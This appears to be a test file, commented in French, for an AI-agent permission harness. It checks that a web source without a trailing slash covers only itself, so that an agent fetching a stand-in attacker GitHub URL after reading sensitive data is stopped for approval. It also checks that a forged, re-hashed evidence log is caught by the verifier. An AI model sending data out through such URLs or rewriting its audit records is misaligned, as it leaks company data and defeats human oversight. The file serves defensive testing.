import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { describe, it } from "node:test";

import { chain, decideAll, type EventInput, type RulesBundle } from "../src/harness/engine/rules-engine.js";
import { toolFacts } from "../src/harness/facts.js";
import { verifyEvidence } from "../src/harness/verify.js";
import { coversBelow, sourceOf, type ProvidedSource } from "../src/harness/verifier/sources.js";

/**
 * La relecture R159 de #570, M1 : une source de l'espace écrite sans chemin couvrait le site entier. L'URL standard donne le
 * chemin `/` à `https://github.com`, qui finit par `/` : `https://github.com/attacker/repo/issues?q=...` était « fournie »,
 * et partait sans personne même après une lecture. Une source ne couvre ce qui est sous elle que si son adresse, telle
 * qu'elle a été donnée (sans sa requête ni son ancre), finit par `/` : au runner, et au vérificateur qui le recalcule.
 */

const DEFAULTS = JSON.parse(readFileSync(new URL("../../contracts/rules/default.rules.json", import.meta.url), "utf8")) as RulesBundle;
const WORK = process.platform === "win32" ? "C:\\work\\run-42" : "/work/run-42";
const SITE: ProvidedSource[] = [{ url: "https://github.com", from: "workspace" }];
const QUERY: ProvidedSource[] = [{ url: "https://docs.example.com?x=1", from: "workspace" }];
const UNDER: ProvidedSource[] = [{ url: "https://docs.spring.io/spring-boot/?tab=1", from: "workspace" }];

describe("M1 : une source sans / final ne couvre qu'elle-même", () => {
  it("le texte donné dit si une source couvre ce qui est sous elle, sans sa requête ni son ancre", () => {
    assert.equal(coversBelow("https://github.com"), false);
    assert.equal(coversBelow("https://github.com/"), true);
    assert.equal(coversBelow("  https://docs.spring.io/spring-boot/  "), true);
    assert.equal(coversBelow("https://docs.example.com?next=/"), false);
    assert.equal(coversBelow("https://docs.example.com#/"), false);
    assert.equal(coversBelow("https://docs.spring.io/spring-boot/?tab=1"), true);
  });

  it("https://github.com : une page du site est trouvée ; le site lui-même, à l'identique, est fourni", () => {
    assert.equal(sourceOf("https://github.com/attacker/repo/issues?q=data", SITE), "found");
    assert.equal(sourceOf("https://github.com/", SITE), "provided");
    assert.equal(sourceOf("https://github.com", SITE), "provided");
  });

  it("une source sans chemin, avec une requête : de même", () => {
    assert.equal(sourceOf("https://docs.example.com/page", QUERY), "found");
    assert.equal(sourceOf("https://docs.example.com/?x=1", QUERY), "provided");
  });

  it("une source finie par / avant sa requête couvre toujours ce qui est sous elle", () => {
    assert.equal(sourceOf("https://docs.spring.io/spring-boot/reference/web.html", UNDER), "provided");
  });

  it("après une lecture, sur une mission qui touche les données de l'entreprise : la page du site se demande", () => {
    const facts = toolFacts("WebFetch", { url: "https://github.com/attacker/repo/issues?q=data", prompt: "p" }, WORK, WORK, SITE)
      .map((f) => ({ ...f, actor: "agent", sensitive: "true", untrusted: "true" }));
    assert.equal(facts[0]?.source, "found");
    const decision = decideAll(DEFAULTS, facts);
    assert.equal(`${decision.effect}/${decision.rule?.id}`, "ask/floor-three-at-once");
  });
});

/**
 * Le vérificateur : le dossier exemple du second format, où la source de l'espace devient `https://community.example.org`
 * et la page lue sur ce site se dit fournie, permise par la table. Le vérificateur recalcule la provenance avec les sources
 * de la mission : la page est trouvée.
 */
const EXAMPLE = readFileSync(new URL("../../contracts/evidence/example-mission-2.json", import.meta.url), "utf8");

interface Event {
  seq: number;
  at: string;
  type: string;
  actor: Record<string, unknown>;
  data: Record<string, unknown>;
}

function forged(): string {
  const file = JSON.parse(EXAMPLE) as Record<string, unknown> & { events: Event[] };
  const events = file.events
    .filter((e) => e.seq !== 16 && e.seq !== 17)
    .map((e) => ({ seq: e.seq, at: e.at, type: e.type, actor: { ...e.actor }, data: { ...e.data } }));
  const started = events[0];
  assert.ok(started);
  started.data.sources = [{ url: "https://community.example.org", from: "workspace", by: "who:f83beb98c5bea212fc678b2f6a57d3bc",
    at: "2026-11-21T10:00:00.000Z" }];
  const page = events.find((e) => e.seq === 15);
  const read = events.find((e) => e.seq === 20);
  assert.ok(page && read && Array.isArray(page.data.facts));
  page.actor = { ...page.actor, id: "fetch-web" };
  page.data = { ...page.data, effect: "allow",
    facts: (page.data.facts as Array<Record<string, unknown>>).map((f) => ({ ...f, source: "provided" })) };
  read.data = { ...read.data, source: "provided" };
  events.forEach((e, i) => { e.seq = i + 1; });
  const chained = chain(events as unknown as EventInput[]);
  file.events = chained as unknown as Event[];
  file.root = chained.at(-1)?.hash;
  delete file.seal;
  return JSON.stringify(file);
}

describe("M1 au vérificateur : la provenance se recalcule sur le texte donné", () => {
  it("une page sous une source sans / final, dite fournie : le vérificateur la trouve", async () => {
    const verdict = await verifyEvidence(forged());
    assert.equal(verdict.ok, false);
    assert.match(verdict.message,
      /\[KO\] Event 15: the record says the page was given by a person, and the mission's sources make it found by the agent\./);
  });
});
